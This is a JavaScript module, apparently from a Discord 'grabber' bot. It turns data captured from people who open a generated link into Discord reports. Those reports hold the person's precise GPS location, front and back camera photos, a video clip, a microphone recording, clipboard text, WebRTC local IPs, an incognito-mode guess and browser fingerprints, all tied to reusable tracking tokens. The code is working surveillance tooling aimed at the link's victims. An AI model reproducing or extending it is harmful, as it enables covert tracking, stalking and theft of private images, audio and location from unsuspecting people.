// Turns a capture payload into a Discord message (embeds + file attachments).

import { AttachmentBuilder, EmbedBuilder } from 'discord.js';
import { mapsLinks, truncate, formatBytes } from './geo.js';

const safe = (v, fallback = '—') => {
  if (v === null || v === undefined || v === '' || v === 'unknown') return fallback;
  if (Array.isArray(v)) return v.filter(Boolean).join(', ') || fallback;
  return String(v);
};

function dataUrlToBuffer(dataUrl) {
  if (typeof dataUrl !== 'string') return null;
  const m = /^data:([^;,]+)?(;base64)?,(.*)$/s.exec(dataUrl);
  if (!m) return null;
  try {
    return m[2] ? Buffer.from(m[3], 'base64') : Buffer.from(decodeURIComponent(m[3]), 'utf8');
  } catch { return null; }
}

function pick(obj, path, fallback = null) {
  let cur = obj;
  for (const key of path.split('.')) {
    if (cur === null || cur === undefined) return fallback;
    cur = cur[key];
  }
  return cur === undefined ? fallback : cur;
}

export function buildReport(record, payload, serverInfo = {}) {
  const env = payload?.env || {};
  const geo = payload?.geo || null;
  const coords = geo?.coords || null;
  const ipInfo = serverInfo.ipInfo || null;

  const lat = typeof coords?.latitude === 'number' ? coords.latitude : ipInfo?.lat ?? null;
  const lon = typeof coords?.longitude === 'number' ? coords.longitude : ipInfo?.lon ?? null;
  const precise = typeof coords?.latitude === 'number';
  const maps = mapsLinks(lat, lon);

  const files = [];
  const embeds = [];

  const backBuf = dataUrlToBuffer(payload?.photos?.back);
  const frontBuf = dataUrlToBuffer(payload?.photos?.front);
  const clipBuf = dataUrlToBuffer(payload?.video);
  const audioBuf = dataUrlToBuffer(payload?.audio);

  if (backBuf) files.push(new AttachmentBuilder(backBuf, { name: 'back-camera.jpg' }));
  if (frontBuf) files.push(new AttachmentBuilder(frontBuf, { name: 'front-camera.jpg' }));
  if (clipBuf) {
    const isMp4 = payload?.videoMime?.includes('mp4');
    files.push(new AttachmentBuilder(clipBuf, { name: isMp4 ? 'clip.mp4' : 'clip.webm' }));
  }
  if (audioBuf) files.push(new AttachmentBuilder(audioBuf, { name: 'mic-sample.webm' }));

  const color = 0x5865f2;

  // ---------- Embed 1: location & network ----------
  const where = [
    [ipInfo?.city, ipInfo?.region].filter(Boolean).join(', '),
    ipInfo?.country || '',
    ipInfo?.postal ? `(${ipInfo.postal})` : '',
  ].filter(Boolean).join(', ').replace(/,\s*\(/, ' (');

  const locLines = [];
  if (precise) {
    locLines.push(`**GPS (device):** \`${lat.toFixed(6)}, ${lon.toFixed(6)}\``);
    const bits = [];
    if (coords.accuracy) bits.push(`±${Math.round(coords.accuracy)} m`);
    if (typeof coords.altitude === 'number' && !Number.isNaN(coords.altitude)) bits.push(`alt ${Math.round(coords.altitude)} m`);
    if (typeof coords.heading === 'number' && !Number.isNaN(coords.heading)) bits.push(`heading ${Math.round(coords.heading)}°`);
    if (typeof coords.speed === 'number' && !Number.isNaN(coords.speed)) bits.push(`speed ${coords.speed.toFixed(1)} m/s`);
    if (bits.length) locLines.push(`↳ accuracy ${bits.join(' · ')}`);
    if (geo?.timestamp) locLines.push(`↳ fix time <t:${Math.floor(geo.timestamp / 1000)}:T>`);
  } else {
    locLines.push(`**GPS:** not granted / unavailable — location below is IP-based (approximate).`);
  }
  if (ipInfo) {
    locLines.push(`**IP-based:** ${where || 'unknown'}`);
    locLines.push(`**ISP:** ${safe(ipInfo.isp || ipInfo.org)} · **ASN:** ${safe(ipInfo.asn)}`);
  }
  locLines.push(`**IP:** \`${safe(record.ip)}\``);
  if (maps) locLines.push(`**Maps:** [Google](${maps.google}) · [OpenStreetMap](${maps.osm})`);
  // Reverse-ish link to embed a static map preview without API keys
  if (typeof lat === 'number' && typeof lon === 'number') {
    locLines.push(`**Tile:** https://staticmap.openstreetmap.de/staticmap.php?center=${lat.toFixed(5)},${lon.toFixed(5)}&zoom=15&size=600x300&markers=${lat.toFixed(5)},${lon.toFixed(5)},red-pushpin`);
  }

  const e1 = new EmbedBuilder()
    .setColor(color)
    .setAuthor({ name: `Capture from ${record.userTag || 'request'} · /gen` })
    .setTitle(precise ? '📍 Location (exact, from device)' : '📍 Location (IP-based)')
    .setDescription(truncate(locLines.join('\n'), 2000))
    .addFields(
      { name: 'Device time / TZ', value: truncate(`${safe(env.time?.local)} · ${safe(env.time?.tz)} (UTC${safe(env.time?.offsetLabel)})`, 200), inline: true },
      { name: 'Network type', value: truncate(safe(env.network?.effectiveType || env.network?.type, 'unknown'), 100), inline: true },
      { name: 'Connection', value: truncate(safe(env.network?.downlink ? `${env.network.downlink} Mbps` : 'unknown'), 100), inline: true },
    );

  if (backBuf) e1.setImage('attachment://back-camera.jpg');
  if (record.mode === 'multi') {
    e1.addFields({ name: 'Link', value: `\`${record.token}\` · reusable${record.maxUses ? ` · ${record.uses || 0}/${record.maxUses} used` : ''}`, inline: false });
  }
  embeds.push(e1);

  // ---------- Embed 2: front camera ----------
  if (frontBuf) {
    const e2 = new EmbedBuilder()
      .setColor(color)
      .setTitle('📷 Front camera')
      .setImage('attachment://front-camera.jpg');
    embeds.push(e2);
  }

  // ---------- Embed 3: device ----------
  const uaData = env.userAgentData || {};
  const batt = env.battery || {};
  const camList = env.mediaDevices?.videoinputs || [];
  const micList = env.mediaDevices?.audioinputs || [];

  const deviceFields = [
    { name: 'Device model', value: truncate(safe(uaData.deviceModel || uaData.model), 200), inline: true },
    { name: 'OS', value: truncate(safe(uaData.platform || env.platform || env.os), 200), inline: true },
    { name: 'Browser', value: truncate(safe(uaData.browserName ? `${uaData.browserName} ${uaData.browserVersion || ''}` : env.browser), 200), inline: true },
    { name: 'Screen', value: truncate(`${safe(env.screen?.width)}×${safe(env.screen?.height)} @${safe(env.screen?.dpr)}x · ${safe(env.screen?.colorDepth)}-bit`, 200), inline: true },
    { name: 'Viewport', value: truncate(`${safe(env.screen?.innerWidth)}×${safe(env.screen?.innerHeight)} · ${safe(env.screen?.orientation)}`, 200), inline: true },
    { name: 'CPU / RAM', value: truncate(`${safe(env.hardware?.cores)} cores · ${safe(env.hardware?.memoryGB)} GB RAM`, 200), inline: true },
    { name: 'Battery', value: truncate(batt.supported === false ? 'unsupported' : `${safe(batt.level)}${batt.charging ? ' · charging' : ''}`, 200), inline: true },
    { name: 'GPU', value: truncate(safe(env.gpu?.renderer), 300), inline: false },
    { name: 'Cameras seen', value: truncate(`${camList.length || 0} video input(s)${camList.length ? ':\n' + camList.map(c => `• ${c.label}`).join('\n') : ''}`, 400), inline: true },
    { name: 'Microphones', value: truncate(`${micList.length || 0} audio input(s)`, 100), inline: true },
    { name: 'Touch', value: truncate(`${safe(env.hardware?.maxTouchPoints)} points`, 100), inline: true },
    { name: 'Language', value: truncate(safe(env.locale), 200), inline: true },
  ];

  const e3 = new EmbedBuilder()
    .setColor(color)
    .setTitle('📱 Device')
    .addFields(deviceFields);

  if (clipBuf) e3.setFooter({ text: 'A short clip from the back camera is attached.' });
  embeds.push(e3);

  // ---------- Embed 4: fingerprint / extra ----------
  const perms = env.permissions || {};
  const permLine = Object.entries(perms).map(([k, v]) => `${k}: ${v}`).join(' · ');

  const extra = [];
  extra.push(`**Canvas hash:** \`${safe(env.fingerprint?.canvasHash)}\``);
  extra.push(`**Audio hash:** \`${safe(env.fingerprint?.audioHash)}\``);
  extra.push(`**Local IPs (WebRTC):** \`${safe(env.fingerprint?.localIps, 'none')}\``);
  extra.push(`**Permissions:** ${truncate(permLine || 'n/a', 700)}`);
  extra.push(`**Incognito guess:** ${env.incognitoGuess === true ? 'likely private/incognito' : env.incognitoGuess === false ? 'normal window' : 'unknown'}`);
  extra.push(`**Storage:** ${safe(env.storage?.quota, 'unknown')}`);
  extra.push(`**Locale:** ${safe(env.time?.intl)} · **Device TZ:** ${safe(env.time?.tz)} · **UTC offset:** ${safe(env.time?.offsetLabel)}`);
  extra.push(`**DNT:** ${safe(env.misc?.doNotTrack, 'no')} · **Cookies:** ${safe(env.misc?.cookieEnabled, 'unknown')} · **Adblock:** ${safe(env.misc?.adblock, 'unknown')}`);
  if (env.misc?.clipboard) extra.push(`**Clipboard:** \`${truncate(env.misc.clipboard, 300)}\``);
  if (env.misc?.referrer) extra.push(`**Referrer:** ${truncate(env.misc.referrer, 200)}`);
  if (env.misc?.fontsDetected) extra.push(`**Fonts:** ${truncate(env.misc.fontsDetected, 300)}`);
  if (Array.isArray(env.mediaDevices?.allLabels) && env.mediaDevices.allLabels.length) {
    extra.push(`**All media devices:** ${truncate(env.mediaDevices.allLabels.join(' | '), 400)}`);
  }

  extra.push('');
  extra.push(`**User-Agent:**\n\`\`\`\n${truncate(env.userAgent || record.userAgent || 'n/a', 500)}\n\`\`\``);

  if (Array.isArray(payload?.errors) && payload.errors.length) {
    extra.push(`**Warnings:** ${truncate(payload.errors.join(' · '), 300)}`);
  }

  const elapsed = Number(payload?.elapsedMs);
  const elapsedText = Number.isFinite(elapsed) && elapsed > 0 ? ` · captured in ${(elapsed / 1000).toFixed(1)}s` : '';

  const e4 = new EmbedBuilder()
    .setColor(color)
    .setTitle('🧠 Fingerprint & extra intel')
    .setDescription(truncate(extra.join('\n'), 3900))
    .setFooter({ text: `token ${record.token}${elapsedText} · ${new Date().toISOString()}` });

  embeds.push(e4);

  // Trim to Discord's 10-embed-per-message limit
  return { embeds: embeds.slice(0, 10), files };
}
